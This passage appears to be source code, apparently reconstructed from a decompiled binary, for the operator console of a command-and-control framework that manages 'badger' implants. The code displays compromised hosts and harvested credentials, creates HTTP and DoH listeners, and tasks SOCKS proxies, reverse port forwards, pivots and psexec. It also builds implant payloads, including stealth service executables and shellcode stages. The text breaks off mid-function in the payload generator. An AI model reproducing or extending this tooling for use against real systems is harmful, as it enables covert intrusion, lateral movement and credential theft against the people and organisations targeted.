        const QStringList vals = {
            o.value(QString::fromUtf8("creduser")).toString(),
            o.value(QString::fromUtf8("credpass")).toString(),
            o.value(QString::fromUtf8("creddomain")).toString(),
            o.value(QString::fromUtf8("crednote")).toString()
        };
        for (int c = 0; c < 4; ++c) {
            QTableWidgetItem *it = new QTableWidgetItem(vals.at(c), 0);
            ui->tableWidget_creds->setItem(i, c, it);
        }
    }
    ui->tableWidget_creds->setSortingEnabled(true);
}

void ControlCentrev2::initLogTab() {
    QWidget *page = qobject_cast<QWidget *>(property("_downloads_widget").value<QObject *>());
    if (!page)
        return;
    const int idx = ui->tabWidget->addTab(page, QString::fromUtf8("Logs"));
    QTabBar *bar = ui->tabWidget->tabBar();
    QPushButton *btn = new QPushButton(this);
    btn->setIcon(QIcon(QString::fromUtf8(":/icons/close.png")));
    btn->setFixedSize(20, 20);
    bar->setTabButton(idx, QTabBar::RightSide, btn);
    QSignalMapper *mapper = new QSignalMapper(this);
    connect(btn, &QPushButton::clicked, mapper, [mapper]() { mapper->map(); });
    mapper->setMapping(btn, page);
    connect(mapper, SIGNAL(mapped(QWidget *)), this, SLOT(closeWidgetbyIndex(QWidget *)));
    ui->tabWidget->setCurrentWidget(page);
}

void ControlCentrev2::logParser(QJsonObject obj) {
    if (!obj.contains(QString::fromUtf8("logs")))
        return;
    QWidget *page = qobject_cast<QWidget *>(property("_downloads_widget").value<QObject *>());
    if (!page)
        return;
    const int idx = ui->tabWidget->addTab(page, QString::fromUtf8("Logs"));
    QTabBar *bar = ui->tabWidget->tabBar();
    QPushButton *btn = new QPushButton(this);
    btn->setIcon(QIcon(QString::fromUtf8(":/icons/close.png")));
    btn->setFixedSize(20, 20);
    bar->setTabButton(idx, QTabBar::RightSide, btn);
    QSignalMapper *mapper = new QSignalMapper(this);
    connect(btn, &QPushButton::clicked, mapper, [mapper]() { mapper->map(); });
    mapper->setMapping(btn, page);
    connect(mapper, SIGNAL(mapped(QWidget *)), this, SLOT(hideWidgetbyIndex(QWidget *)));
    ui->tabWidget->setCurrentWidget(page);
    if (DownloadedFiles *df = qobject_cast<DownloadedFiles *>(page))
        df->configureLogObject(obj.value(QString::fromUtf8("logs")).toObject());
}

void ControlCentrev2::hideWidgetbyIndex(QWidget *w) {
    const int idx = ui->tabWidget->indexOf(w);
    if (idx >= 0)
        ui->tabWidget->removeTab(idx);
}

void ControlCentrev2::closeWidgetbyIndex(QWidget *w) {
    const int idx = ui->tabWidget->indexOf(w);
    if (idx >= 0)
        ui->tabWidget->removeTab(idx);
    if (w)
        w->deleteLater();
}

void ControlCentrev2::listenerParser(QJsonObject obj) {
    QTableWidget *table = ui->tableWidget_listener;
    table->setSortingEnabled(false);
    const QStringList keys = obj.keys();
    table->setRowCount(keys.size());
    for (int r = 0; r < keys.size(); ++r) {
        const QString key = keys.at(r);
        const QJsonObject o = obj.value(key).toObject();
        const QString host = o.value(QString::fromUtf8("host")).toString();
        const QString port = o.value(QString::fromUtf8("port")).toString();
        const bool ssl = o.value(QString::fromUtf8("ssl")).toBool(false);
        const QString osType = o.value(QString::fromUtf8("os_type")).toString();
        const bool authOta = o.value(QString::fromUtf8("auth_type")).toBool(false);
        const QJsonArray uris = o.value(QString::fromUtf8("c2_uri")).toArray();
        QStringList uriList;
        for (int i = 0; i < uris.size(); ++i)
            uriList.append(uris.at(i).toString());
        const QString uri = uriList.join(QString::fromUtf8(","));
        const QStringList cols = {
            key, host, port,
            ssl ? QString::fromUtf8("Yes") : QString::fromUtf8("No"),
            osType,
            authOta ? QString::fromUtf8("OTA") : QString::fromUtf8("Regular"),
            uri
        };
        for (int c = 0; c < cols.size(); ++c) {
            QTableWidgetItem *it = new QTableWidgetItem(cols.at(c), 0);
            it->setFlags(it->flags() & ~Qt::ItemIsEditable);
            table->setItem(r, c, it);
        }
    }
    table->horizontalHeader()->setSectionResizeMode(0, QHeaderView::ResizeToContents);
    table->setSortingEnabled(true);
}

void ControlCentrev2::userParser(QJsonObject obj) {
    QTableWidget *act = ui->tableWidget_act_users;
    QTableWidget *inact = ui->tableWidget_inact_users;
    act->setSortingEnabled(false);
    inact->setSortingEnabled(false);
    auto fill = [](QTableWidget *table, const QJsonObject &map) {
        const QStringList keys = map.keys();
        table->setRowCount(keys.size());
        for (int r = 0; r < keys.size(); ++r) {
            const QString key = keys.at(r);
            QTableWidgetItem *i0 = new QTableWidgetItem(key, 0);
            i0->setFlags(i0->flags() & ~Qt::ItemIsEditable);
            table->setItem(r, 0, i0);
            QTableWidgetItem *i1 = new QTableWidgetItem(map.value(key).toString(), 0);
            i1->setFlags(i1->flags() & ~Qt::ItemIsEditable);
            table->setItem(r, 1, i1);
        }
    };
    fill(act, obj.value(QString::fromUtf8("active")).toObject());
    fill(inact, obj.value(QString::fromUtf8("inactive")).toObject());
    act->setSortingEnabled(true);
    inact->setSortingEnabled(true);
}

void ControlCentrev2::payloadParser(QJsonObject obj) {
    PayloadProfiler *dlg = new PayloadProfiler(this);
    dlg->setAttribute(Qt::WA_DeleteOnClose);
    dlg->setProperty("_ws", property("_ws"));
    dlg->setProperty("_payload_configs", obj);
    dlg->setProperty("_last_saved_directory", ccLastDir(this));
    dlg->show();
}

void ControlCentrev2::autorunParser(QJsonArray arr) {
    AutorunViewer *dlg = new AutorunViewer(this);
    dlg->setAttribute(Qt::WA_DeleteOnClose);
    dlg->setProperty("_ws", property("_ws"));
    dlg->setProperty("_autoruns", arr);
    dlg->setProperty("_help_map_ptr", property("_help_map"));
    dlg->show();
}

void ControlCentrev2::addChildTree(QTreeWidgetItem *parent, QJsonObject obj) {
    if (!parent)
        return;
    const QJsonArray dirs = obj.value(QString::fromUtf8("dir")).toArray();
    for (int i = 0; i < dirs.size(); ++i) {
        const QString dir = dirs.at(i).toString();
        QTreeWidgetItem *child = new QTreeWidgetItem();
        child->setData(0, Qt::DisplayRole, dir);
        child->setData(1, Qt::DisplayRole, QString::fromUtf8("dir"));
        parent->addChild(child);
        addChildTree(child, obj.value(dir).toObject());
    }
    const QJsonObject files = obj.value(QString::fromUtf8("file")).toObject();
    const QStringList keys = files.keys();
    for (const QString &key : keys) {
        QTreeWidgetItem *child = new QTreeWidgetItem();
        child->setData(0, Qt::DisplayRole, key);
        child->setData(1, Qt::DisplayRole, QString::fromUtf8("file"));
        child->setData(2, Qt::DisplayRole, files.value(key).toString());
        parent->addChild(child);
    }
}

void ControlCentrev2::badgerQParser(QJsonObject obj) {
    ui->treeWidget_filemeta->clear();
    ui->dockWidget->show();
    ui->dockWidget->raise();
    ui->treeWidget_filemeta->setColumnCount(1);
    ui->treeWidget_filemeta->header()->setSectionResizeMode(QHeaderView::ResizeToContents);
    ui->treeWidget_filemeta->setHeaderHidden(true);
    const QStringList keys = obj.keys();
    for (const QString &key : keys) {
        QTreeWidgetItem *top = new QTreeWidgetItem(ui->treeWidget_filemeta);
        top->setData(0, Qt::DisplayRole, key);
        const QJsonArray arr = obj.value(key).toArray();
        for (int i = 0; i < arr.size(); ++i) {
            QTreeWidgetItem *child = new QTreeWidgetItem(top);
            child->setData(0, Qt::DisplayRole, arr.at(i).toString());
        }
    }
}

void ControlCentrev2::configureBadgerColumns(QJsonObject obj) {
    static const char *keys[] = {
        "lid", "lhost", "eip", "iip", "bid", "bhost", "uid", "lseenT",
        "lseenS", "pid", "tid", "process", "sarch", "parch", "pstream", "note", "type"
    };
    for (int col = 0; col < 17; ++col) {
        const QString key = QString::fromLatin1(keys[col]);
        if (obj.contains(key))
            ui->tableWidget_badger->setColumnHidden(col, obj.value(key).toBool(false));
    }
}

void ControlCentrev2::configureDownloadObject(QJsonObject obj, bool reset) {
    const QJsonObject files = obj.value(QString::fromUtf8("file")).toObject();
    if (files.isEmpty())
        return;
    QTableWidget *table = ui->tableWidget_downloads;
    table->setSortingEnabled(false);
    if (reset)
        table->setRowCount(0);
    const QStringList keys = files.keys();
    for (const QString &key : keys) {
        const QString value = files.value(key).toString();
        int existing = -1;
        for (int r = 0; r < table->rowCount(); ++r) {
            if (ccCell(table, r, 0) == key) {
                existing = r;
                break;
            }
        }
        table->blockSignals(true);
        if (existing >= 0) {
            if (QTableWidgetItem *it = table->item(existing, 1))
                it->setText(value);
        } else {
            const int row = table->rowCount();
            table->insertRow(row);
            table->setItem(row, 0, new QTableWidgetItem(key));
            table->setItem(row, 1, new QTableWidgetItem(value));
        }
        table->blockSignals(false);
    }
    table->setSortingEnabled(true);
}

void ControlCentrev2::badgerParser(QJsonObject obj) {
    QTableWidget *table = ui->tableWidget_badger;
    table->setSortingEnabled(false);
    QJsonObject badgers = property("_badgers").toJsonObject();
    const QStringList keys = obj.keys();
    for (const QString &key : keys) {
        const QJsonObject o = obj.value(key).toObject();
        const QString c2id = o.value(QString::fromUtf8("b_c2_id")).toString();
        const QString c2 = o.value(QString::fromUtf8("b_c2")).toString();
        const QString eip = o.value(QString::fromUtf8("b_l_ip")).toString();
        const QString iip = o.value(QString::fromUtf8("b_ip")).toString();
        const QString host = o.value(QString::fromUtf8("b_h_name")).toString();
        const QString uid = o.value(QString::fromUtf8("b_uid")).toString();
        const QString seenRaw = o.value(QString::fromUtf8("b_seen")).toString();
        const QString pid = o.value(QString::fromUtf8("b_pid")).toString();
        const QString tid = o.value(QString::fromUtf8("b_tid")).toString();
        const QString pname = o.value(QString::fromUtf8("b_p_name")).toString();
        const QString bld = o.value(QString::fromUtf8("b_bld")).toString();
        const QString wver = o.value(QString::fromUtf8("b_wver")).toString();
        const QString arch = o.value(QString::fromUtf8("b_arch")).toString();
        const QString pipeline = o.value(QString::fromUtf8("pipeline")).toString();
        const QString btype = o.value(QString::fromUtf8("b_type")).toString();
        const bool dead = o.value(QString::fromUtf8("dead")).toBool(false);
        const QString note = o.contains(QString::fromUtf8("note"))
                                 ? o.value(QString::fromUtf8("note")).toString()
                                 : QString();
        const QString textColor = o.contains(QString::fromUtf8("text_color"))
                                      ? o.value(QString::fromUtf8("text_color")).toString()
                                      : QString();
        const QString bgColor = o.contains(QString::fromUtf8("bg_color"))
                                    ? o.value(QString::fromUtf8("bg_color")).toString()
                                    : QString();
        QDateTime seen = QDateTime::fromString(seenRaw, QString::fromUtf8("MM-dd-yyyy HH:mm:ss"));
        seen.setTimeSpec(Qt::UTC);
        const QDateTime localSeen = seen.toTimeSpec(Qt::LocalTime);
        const QString seenText = localSeen.toString(QString::fromUtf8("MM-dd-yyyy HH:mm:ss"));
        const qint64 seenEpoch = localSeen.toSecsSinceEpoch();

        int row = -1;
        const bool existed = badgers.contains(key);
        if (existed) {
            for (int r = 0; r < table->rowCount(); ++r) {
                if (ccCell(table, r, 4) == key) {
                    row = r;
                    break;
                }
            }
        }
        if (row < 0) {
            row = table->rowCount();
            table->insertRow(row);
        }

        // Stop an old timer for this badger before recreating it.
        if (QMap<QString, QTimer *> *timers = ccTimerMap(this))
            ccRemoveBadgerTimers(this, timers, key);

        const QStringList cols = {
            c2id, c2, eip, iip, key, host, uid, seenText, QString::number(
                QDateTime::currentSecsSinceEpoch() - seenEpoch),
            pid, tid, pname, bld + QString::fromUtf8(" (") + wver + QString::fromUtf8(")"),
            arch, pipeline, note, btype
        };
        table->blockSignals(true);
        for (int c = 0; c < 17 && c < cols.size(); ++c) {
            QTableWidgetItem *it = table->item(row, c);
            if (!it) {
                it = new QTableWidgetItem(cols.at(c), 0);
                table->setItem(row, c, it);
            } else {
                it->setText(cols.at(c));
            }
            it->setFlags(it->flags() & ~Qt::ItemIsEditable);
        }
        if (!dead) {
            QColor fg, bg;
            if (!textColor.isEmpty() && QColor::isValidColor(textColor))
                fg.setNamedColor(textColor);
            if (!bgColor.isEmpty() && QColor::isValidColor(bgColor))
                bg.setNamedColor(bgColor);
            for (int c = 0; c < table->columnCount(); ++c) {
                QTableWidgetItem *it = table->item(row, c);
                if (!it)
                    continue;
                if (fg.isValid())
                    it->setForeground(QBrush(fg));
                if (bg.isValid())
                    it->setBackground(QBrush(bg));
            }
        }
        ItemDelegatePaint *delegate = new ItemDelegatePaint(nullptr);
        delegate->setBadgerDeadColor(dead);
        table->setItemDelegateForRow(row, delegate);

        QTimer *timer = new QTimer(this);
        connect(timer, &QTimer::timeout, this, [table, row, seenEpoch]() {
            if (row < table->rowCount()) {
                if (QTableWidgetItem *it = table->item(row, 8))
                    it->setText(QString::number(QDateTime::currentSecsSinceEpoch() - seenEpoch));
            }
        });
        timer->start(1000);
        if (QMap<QString, QTimer *> *timers = ccTimerMap(this))
            timers->insert(key, timer);

        table->blockSignals(false);
        badgers.insert(key, o);
    }
    setProperty("_badgers", badgers);
    hideDeadBadgers();
    table->setSortingEnabled(true);
}

// ---------------------------------------------------------------------------
// Logging / scratchpad / chat helpers
// ---------------------------------------------------------------------------

void ControlCentrev2::logWriter(QJsonObject obj) {
    const QJsonValue typeVal = obj.value(QString::fromUtf8("type"));
    const QString type = typeVal.toString();
    const QByteArray data = QByteArray::fromBase64(
        obj.value(QString::fromUtf8("info")).toString().toUtf8());
    if (obj.contains(QString::fromUtf8("path")) &&
        !obj.value(QString::fromUtf8("path")).toString().isEmpty()) {
        const QString path = obj.value(QString::fromUtf8("path")).toString();
        QFile file(path);
        if (file.open(QIODevice::WriteOnly)) {
            file.write(data);
            file.flush();
            file.close();
            ccShowCopyMessage(this, QString::fromUtf8("Saved"),
                              QString::fromUtf8("File saved to "), path);
        } else {
            ccShowMessage(this, QString::fromUtf8("Error"),
                          QString::fromUtf8("Unable to open file"));
        }
        return;
    }
    if (type == QString::fromUtf8("jpg") || type == QString::fromUtf8("png") ||
        type == QString::fromUtf8("jpeg") || type == QString::fromUtf8("bmp")) {
        QPixmap pix;
        if (pix.loadFromData(data)) {
            QScrollArea *scroll = new QScrollArea(this);
            QLabel *label = new QLabel(scroll);
            label->setPixmap(pix);
            label->setBackgroundRole(QPalette::Base);
            label->setSizePolicy(QSizePolicy::Ignored, QSizePolicy::Ignored);
            label->setScaledContents(true);
            scroll->setBackgroundRole(QPalette::Dark);
            scroll->setWidget(label);
            scroll->setMaximumSize(pix.width(), pix.height());
            const int idx = ui->tabWidget->addTab(scroll, QString::fromUtf8("Ratel::Screenshot"));
            QTabBar *bar = ui->tabWidget->tabBar();
            QPushButton *btn = new QPushButton(scroll);
            btn->setIcon(QIcon(QString::fromUtf8(":/icons/close.png")));
            btn->setFixedSize(20, 20);
            bar->setTabButton(idx, QTabBar::RightSide, btn);
            QSignalMapper *mapper = new QSignalMapper(this);
            connect(btn, &QPushButton::clicked, mapper, [mapper]() { mapper->map(); });
            mapper->setMapping(btn, scroll);
            connect(mapper, SIGNAL(mapped(QWidget *)), this, SLOT(closeWidgetbyIndex(QWidget *)));
            ui->tabWidget->setCurrentWidget(scroll);
            scroll->setAttribute(Qt::WA_DeleteOnClose);
        } else {
            ccShowMessage(this, QString::fromUtf8("Error"),
                          QString::fromUtf8("Unable to load image"));
        }
        return;
    }
    static const QStringList textTypes = {
        QString::fromUtf8("txt"), QString::fromUtf8("log"), QString::fromUtf8("ps1"),
        QString::fromUtf8("bat"), QString::fromUtf8("sh"), QString::fromUtf8("key"),
        QString::fromUtf8("pem"), QString::fromUtf8("crt"), QString::fromUtf8("conf"),
        QString::fromUtf8("xml"), QString::fromUtf8("json")
    };
    if (textTypes.contains(type)) {
        ui->textEdit_scratchpad->document()->setPlainText(QString::fromUtf8(data));
        setProperty("_scratchpad_editable", true);
        ui->textEdit_scratchpad->setReadOnly(true);
        ui->dockWidget->show();
        ui->dockWidget->raise();
        ui->tabWidget_pads->setCurrentIndex(0);
    }
}

void ControlCentrev2::on_pushButton_scratchpad_clicked() {
    const bool editable = property("_scratchpad_editable").toBool();
    if (!editable) {
        setProperty("_scratchpad_editable", true);
        ui->textEdit_scratchpad->setReadOnly(true);
        ui->textEdit_scratchpad->setStyleSheet(QString());
    } else {
        setProperty("_scratchpad_editable", false);
        ui->textEdit_scratchpad->setReadOnly(false);
        ui->textEdit_scratchpad->setStyleSheet(QString());
    }
    // recovered partial: original toggled between two global stylesheet strings
    // (unk_9DE328 / badgerStyleSheet) that were not recovered as named data.
}

void ControlCentrev2::on_pushButton_scratchpad_clear_clicked() {
    ui->textEdit_scratchpad->clear();
}

void ControlCentrev2::on_pushButton_savefile_clicked() {
    const QString path = QFileDialog::getSaveFileName(
        this, QString::fromUtf8("Save to file"), QString(), ccLastDir(this),
        nullptr, QFileDialog::DontUseNativeDialog);
    if (path.isEmpty())
        return;
    ccUpdateLastDirFromPath(this, path);
    QFile file(path);
    if (!file.open(QIODevice::WriteOnly)) {
        ccShowMessage(this, QString::fromUtf8("Error"), QString::fromUtf8("Unable to open file"));
        return;
    }
    QTextStream out(&file);
    out << ui->textEdit_scratchpad->toPlainText();
    file.flush();
    file.close();
    ccShowCopyMessage(this, QString::fromUtf8("Saved"),
                      QString::fromUtf8("File saved to "), path);
}

void ControlCentrev2::on_lineEdit_searchfree_returnPressed() {
    const QString text = ui->lineEdit_searchfree->text();
    if (text.isEmpty())
        return;
    QTextCursor cursor = ui->textEdit_scratchpad->textCursor();
    if (cursor.atEnd())
        ui->textEdit_scratchpad->moveCursor(QTextCursor::Start);
    else
        ui->textEdit_scratchpad->moveCursor(QTextCursor::End);
    if (!ui->textEdit_scratchpad->find(text))
        ui->textEdit_scratchpad->moveCursor(QTextCursor::Start);
}

void ControlCentrev2::on_pushButton_searchback_clicked() {
    ui->textEdit_scratchpad->find(ui->lineEdit_searchfree->text(), QTextDocument::FindBackward);
}

void ControlCentrev2::on_pushButton_searchforward_clicked() {
    if (!ui->textEdit_scratchpad->find(ui->lineEdit_searchfree->text()))
        ui->textEdit_scratchpad->moveCursor(QTextCursor::Start);
}

// ---------------------------------------------------------------------------
// Simple request slots (task senders)
// ---------------------------------------------------------------------------

void ControlCentrev2::get_socks_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 51);
    sendWMessage(o);
}

void ControlCentrev2::get_rportfwd_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 60);
    sendWMessage(o);
}

void ControlCentrev2::get_tcp_pivots_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 56);
    sendWMessage(o);
}

void ControlCentrev2::addhttplistener_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 61);
    o.insert(QString::fromUtf8("type"), QString::fromUtf8("http"));
    sendWMessage(o);
}

void ControlCentrev2::adddohlistener_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 61);
    o.insert(QString::fromUtf8("type"), QString::fromUtf8("doh"));
    sendWMessage(o);
}

void ControlCentrev2::view_payload_config_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 31);
    o.insert(QString::fromUtf8("edit"), false);
    sendWMessage(o);
}

void ControlCentrev2::load_clickscript_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 43);
    o.insert(QString::fromUtf8("type"), QString::fromUtf8("get"));
    sendWMessage(o);
}

void ControlCentrev2::rootPageChanger_clicked() {
    QString result;
    RootPageChanger dlg(&result, this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() == QDialog::Accepted && !result.isEmpty()) {
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 29);
        o.insert(QString::fromUtf8("root_page"), result);
        sendWMessage(o);
    }
}

void ControlCentrev2::mitremap_clicked() {
    const QString path = QFileDialog::getSaveFileName(
        this, QString::fromUtf8("Save to file"), QString(), ccLastDir(this),
        nullptr, QFileDialog::DontUseNativeDialog);
    if (path.isEmpty())
        return;
    ccUpdateLastDirFromPath(this, path);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 27);
    o.insert(QString::fromUtf8("path"), path);
    sendWMessage(o);
}

void ControlCentrev2::mitretemactivity_clicked() {
    const QString path = QFileDialog::getSaveFileName(
        this, QString::fromUtf8("Save to file"), QString(), ccLastDir(this),
        nullptr, QFileDialog::DontUseNativeDialog);
    if (path.isEmpty())
        return;
    ccUpdateLastDirFromPath(this, path);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 38);
    o.insert(QString::fromUtf8("path"), path);
    sendWMessage(o);
}

void ControlCentrev2::useractivity_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 37);
    sendWMessage(o);
}

void ControlCentrev2::useragentValidation_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 63);
    sendWMessage(o);
}

void ControlCentrev2::enableDohLogs_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 49);
    sendWMessage(o);
}

void ControlCentrev2::listlogs_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 23);
    o.insert(QString::fromUtf8("log_view"), QString::fromUtf8("logs"));
    sendWMessage(o);
}

void ControlCentrev2::downloads_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 23);
    o.insert(QString::fromUtf8("log_view"), QString::fromUtf8("downloads"));
    sendWMessage(o);
}

void ControlCentrev2::show_q_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 19);
    sendWMessage(o);
}

void ControlCentrev2::on_pushButton_badgercmdq_clicked() {
    show_q_clicked();
}

void ControlCentrev2::show_badger_auth_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 21);
    o.insert(QString::fromUtf8("get"), QString());
    sendWMessage(o);
}

void ControlCentrev2::showhosted_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 11);
    sendWMessage(o);
}

void ControlCentrev2::viewautoruns_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 34);
    sendWMessage(o);
}

void ControlCentrev2::on_pushButton_psexecview_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 13);
    o.insert(QString::fromUtf8("type"), QString::fromUtf8("psexec_config"));
    sendWMessage(o);
}

void ControlCentrev2::on_pushButton_serverconfig_clicked() {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 22);
    sendWMessage(o);
}

void ControlCentrev2::on_toolButton_user_clicked() {
    ui->toolButton_user->showMenu();
}

void ControlCentrev2::on_toolButton_profile_clicked() {
    ui->toolButton_profile->showMenu();
}

void ControlCentrev2::on_toolButton_server_clicked() {
    ui->toolButton_server->showMenu();
}

void ControlCentrev2::on_toolButton_commander_clicked() {
    ui->toolButton_commander->showMenu();
}

void ControlCentrev2::enableShortCutKeys() {
    QSignalMapper *mapper = new QSignalMapper(this);
    const QStringList tabKeys = {
        QString::fromUtf8("Alt+1"), QString::fromUtf8("Alt+2"),
        QString::fromUtf8("Alt+3"), QString::fromUtf8("Alt+4")
    };
    for (int i = 0; i < tabKeys.size(); ++i) {
        auto *sc = new QShortcut(QKeySequence(tabKeys.at(i)), this);
        connect(sc, SIGNAL(activated()), mapper, SLOT(map()));
        mapper->setMapping(sc, i);
    }
    connect(mapper, SIGNAL(mapped(int)), ui->tabWidget, SLOT(setCurrentIndex(int)));
    ui->toolButton_commander->setShortcut(QKeySequence(QString::fromUtf8("Ctrl+1")));
    ui->toolButton_user->setShortcut(QKeySequence(QString::fromUtf8("Ctrl+2")));
    ui->toolButton_profile->setShortcut(QKeySequence(QString::fromUtf8("Ctrl+3")));
    ui->toolButton_server->setShortcut(QKeySequence(QString::fromUtf8("Ctrl+4")));
    auto *scHttp = new QShortcut(QKeySequence(QString::fromUtf8("Ctrl+H")), this);
    connect(scHttp, &QShortcut::activated, this, &ControlCentrev2::addhttplistener_clicked);
    auto *scDoh = new QShortcut(QKeySequence(QString::fromUtf8("Ctrl+D")), this);
    connect(scDoh, &QShortcut::activated, this, &ControlCentrev2::adddohlistener_clicked);
    auto *scPayload = new QShortcut(QKeySequence(QString::fromUtf8("Ctrl+P")), this);
    connect(scPayload, &QShortcut::activated, this, &ControlCentrev2::view_payload_config_clicked);
    auto *scLogs = new QShortcut(QKeySequence(QString::fromUtf8("Alt+L")), this);
    connect(scLogs, &QShortcut::activated, this, &ControlCentrev2::listlogs_clicked);
}


// ---------------------------------------------------------------------------
// Hosted files / dashboard / badger loading
// ---------------------------------------------------------------------------

void ControlCentrev2::showHosted(QJsonObject obj) {
    QStringList files;
    const QStringList keys = obj.keys();
    for (const QString &k : keys)
        files.append(k);
    QStringList &ref = files;
    ShowHostedFiles *dlg = new ShowHostedFiles(ccWs(this), ref, this);
    dlg->setAttribute(Qt::WA_DeleteOnClose);
    dlg->show();
}

void ControlCentrev2::updateDashboard(QJsonObject obj) {
    const int badgers = obj.value(QString::fromUtf8("badgers")).toInt(0);
    const int pivots = obj.value(QString::fromUtf8("pivot_badgers")).toInt(0);
    const int privileged = obj.value(QString::fromUtf8("privileged_badgers")).toInt(0);
    const int workstations = obj.value(QString::fromUtf8("workstations")).toInt(0);
    const int users = obj.value(QString::fromUtf8("users")).toInt(0);
    const int extIps = obj.value(QString::fromUtf8("external_ip_list")).toInt(0);
    if (obj.contains(QString::fromUtf8("web_activity")))
        ui->textEdit_webactivity->setText(
            obj.value(QString::fromUtf8("web_activity")).toString());

    auto setLbl = [this](const char *prop, const QString &text) {
        if (QLabel *l = qobject_cast<QLabel *>(property(prop).value<QObject *>()))
            l->setText(text + QString::fromUtf8("   "));
    };
    setLbl("_lbl_badger", QString::fromUtf8("Badger: ") + QString::number(badgers));
    setLbl("_lbl_pivot", QString::fromUtf8("Pivot: ") + QString::number(pivots));
    setLbl("_lbl_extips", QString::fromUtf8("Ext IPs: ") + QString::number(extIps));
    setLbl("_lbl_privileged", QString::fromUtf8("Privileged: ") + QString::number(privileged));
    setLbl("_lbl_operators", QString::fromUtf8("Operators: ") + QString::number(users));
    setLbl("_lbl_workstations", QString::fromUtf8("Workstations: ") + QString::number(workstations));
}

void ControlCentrev2::hideDeadBadgers() {
    QTableWidget *table = ui->tableWidget_badger;
    QMutex *mutex = ccMutex(this);
    QMutexLocker locker(mutex);
    Q_UNUSED(locker);
    table->blockSignals(true);
    const bool hide = property("_hide_dead_badgers").toBool();
    if (!hide) {
        for (int r = 0; r < table->rowCount(); ++r)
            table->showRow(r);
    } else {
        const QJsonObject badgers = property("_badgers").toJsonObject();
        QSet<QString> dead;
        const QStringList keys = badgers.keys();
        for (const QString &k : keys) {
            const QJsonObject o = badgers.value(k).toObject();
            if (o.value(QString::fromUtf8("dead")).toBool(false))
                dead.insert(k);
        }
        for (int r = 0; r < table->rowCount(); ++r) {
            if (dead.contains(ccCell(table, r, 4)))
                table->hideRow(r);
            else
                table->showRow(r);
        }
    }
    table->blockSignals(false);
}

void ControlCentrev2::build_stage(int row, QString arch, QString ret) {
    const QString listenerName = ccCell(ui->tableWidget_listener, row, 0);
    const QString port = ccCell(ui->tableWidget_listener, row, 2);
    const QString uri = ccCell(ui->tableWidget_listener, row, 6);
    if (port == QString::fromUtf8("53") && uri == QString::fromUtf8("dns-query")) {
        ccShowMessage(this, QString::fromUtf8("Error"),
                      QString::fromUtf8("Stages are not supported for DNS/DOH badgers"));
        return;
    }
    QString filename;
    if (arch != QString::fromUtf8("x64")) {
        if (ret == QString::fromUtf8("rtl"))
            filename = QString::fromUtf8("stage_x86_rtl.bin");
        else if (ret == QString::fromUtf8("wait"))
            filename = QString::fromUtf8("stage_x86_wait.bin");
    } else {
        if (ret == QString::fromUtf8("rtl"))
            filename = QString::fromUtf8("stage_x64_rtl.bin");
        else if (ret == QString::fromUtf8("wait"))
            filename = QString::fromUtf8("stage_x64_wait.bin");
    }
    QString name;
    GetFileName dlg(&name, this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() != QDialog::Accepted)
        return;
    if (!name.isEmpty())
        filename = name;
    const QString dir = QFileDialog::getExistingDirectory(
        this, QString::fromUtf8("Save to folder"), ccLastDir(this),
        QFileDialog::DontUseNativeDialog);
    if (dir.isEmpty())
        return;
    ccSetLastDir(this, dir);
    const QString path = dir + QString::fromUtf8("/") + filename;
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 40);
    o.insert(QString::fromUtf8("build"), true);
    o.insert(QString::fromUtf8("arch"), arch);
    o.insert(QString::fromUtf8("save_path"), path);
    o.insert(QString::fromUtf8("listener_name"), listenerName);
    o.insert(QString::fromUtf8("ret"), ret);
    sendWMessage(o);
}

void ControlCentrev2::listener_payload_generator(int row, int payloadType, int arch) {
    const QString listenerName = ccCell(ui->tableWidget_listener, row, 0);
    const QString port = ccCell(ui->tableWidget_listener, row, 2);
    const QString uri = ccCell(ui->tableWidget_listener, row, 6);
    const QString svcName = QString::fromUtf8("NA");
    const QString svcDesc = QString::fromUtf8("NA");
    int dnsType = -1;
    if (port == QString::fromUtf8("53") && uri == QString::fromUtf8("dns-query")) {
        SelectDnsBadgerType dlg(&dnsType, this);
        dlg.setAttribute(Qt::WA_DeleteOnClose);
        if (dlg.exec() != QDialog::Accepted)
            return;
    }
    QString filename;
    switch (payloadType) {
    case 1: filename = arch ? QString::fromUtf8("badger_x64_rtl.bin") : QString::fromUtf8("badger_x86_rtl.bin"); break;
    case 2: filename = arch ? QString::fromUtf8("badger_x64_wait.bin") : QString::fromUtf8("badger_x86_wait.bin"); break;
    case 4: filename = arch ? QString::fromUtf8("badger_x64.dll") : QString::fromUtf8("badger_x86.dll"); break;
    case 5: filename = arch ? QString::fromUtf8("badger_x64_svc.exe") : QString::fromUtf8("badger_x86_svc.exe"); break;
    case 8: filename = QString::fromUtf8("badger_x64_stealth_rtl.bin"); break;
    case 9: filename = QString::fromUtf8("badger_x64_stealth_wait.bin"); break;
    case 10: filename = QString::fromUtf8("badger_x64_stealth_svc.exe"); break;
    case 11: filename = arch ? QString::fromUtf8("badger_x64_min_rtl.bin") : QString::fromUtf8("badger_x86_min_rtl.bin"); break;
